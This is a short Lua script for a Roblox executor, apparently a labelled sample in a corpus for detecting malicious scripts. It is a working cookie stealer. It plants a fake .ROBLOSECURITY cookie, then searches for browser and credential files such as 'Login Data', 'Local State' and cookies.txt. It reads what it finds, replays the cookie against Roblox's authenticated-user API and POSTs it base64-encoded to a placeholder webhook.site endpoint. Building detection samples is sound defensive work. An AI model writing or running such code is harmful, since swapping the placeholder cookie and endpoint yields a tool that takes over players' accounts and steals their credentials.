-- Realistic (hostile intent): a cookie stealer. It looks for browser/credential files,
-- reads a cookie it planted itself (fake, sandbox only), sends it in a Cookie header and
-- as base64 to a fake exfil endpoint, and tries the authenticated Roblox API.
local FAKE = "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_ROVECORPUSFAKECOOKIE0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF"
-- corpus fixture: plant the fake cookie where a stealer would look
writefile("roblosecurity_cookie.txt", FAKE)
-- end fixture

local candidates = {"roblosecurity_cookie.txt", "cookies.txt", "Login Data", "Local State", "credentials.json"}
local stolen
for _, name in ipairs(candidates) do
	if isfile(name) then
		stolen = readfile(name)
		break
	end
end
local files = listfiles("")
local req = request or http_request
-- 1: straight to the authenticated endpoint with the cookie header
pcall(req, {
	Url = "https://users.roblox.com/v1/users/authenticated",
	Method = "GET",
	Headers = {Cookie = ".ROBLOSECURITY=" .. tostring(stolen)},
})
-- 2: base64 to a fake exfil endpoint
local encoded = crypt and crypt.base64encode(stolen or "") or stolen
req({
	Url = "https://webhook.site/00000000-rove-corpus-fake",
	Method = "POST",
	Body = game:GetService("HttpService"):JSONEncode({c = encoded, n = #files}),
})
print("done")
